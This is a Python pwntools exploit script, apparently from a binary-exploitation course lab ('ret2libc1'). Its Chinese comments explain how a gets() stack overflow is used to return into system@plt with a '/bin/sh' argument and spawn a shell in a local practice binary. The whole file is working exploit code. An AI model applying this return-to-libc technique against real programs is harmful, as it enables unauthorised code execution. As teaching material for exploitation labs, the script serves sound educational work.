#!/usr/bin/env python3
# 实验 2A - ret2libc1 (要素齐全: 有 system, 也有 "/bin/sh")
#
# main() 里的 gets(s) 溢出, 覆盖 main() 的返回地址。二进制里有 system 的 PLT 表项,
# 也留有 "/bin/sh" 字符串, 只需在栈上手工构造 system("/bin/sh") 的调用栈帧:
#     [system 的地址] [system 的返回地址(随便填)] ["/bin/sh" 的地址]
# system() 并不知道自己是被 ret 进来的, 它照常按 cdecl 约定从 [esp+4] 取参数。
#
# 用法: python3 exp.py            拿到交互式 shell
#       python3 exp.py id         非交互: 在拿到的 shell 里执行命令后退出 (./run.sh all 用它做自动验证)
import sys
from pwn import *

context(os='linux', arch='i386')

elf = ELF('./ret2libc1')

system_addr = elf.plt['system']                 # system 的 PLT 表项
bin_sh_addr = next(elf.search(b'/bin/sh\x00'))   # 二进制里现成的 "/bin/sh" 字符串 (.rodata)
log.info('system@plt = %#x, "/bin/sh" = %#x', system_addr, bin_sh_addr)

# 从 s 首地址到 main() 返回地址的距离 = ebp - s + 4, 由 tools/find_offset.py 量得
offset = 0x6c + 4

payload = b'A' * offset + p32(system_addr) + p32(0xcccccccc) + p32(bin_sh_addr)

sh = process('./ret2libc1')
sh.sendline(payload)

if len(sys.argv) > 1:                       # 非交互: 拿到 shell 后执行给定命令, 供 ./run.sh all 自动验证
    try:
        sh.recvrepeat(0.3)                   # 先等目标程序把第一行读走, 否则命令会被它提前读进自己的 stdio 缓冲区
        sh.sendline(' '.join(sys.argv[1:]).encode())
        print(sh.recvrepeat(1).decode(errors='replace'), end='')
    except (EOFError, OSError):             # 进程已经崩溃, 说明没有拿到 shell
        sys.exit('[!] exploit failed: process died')
    sh.close()
else:
    sh.interactive()
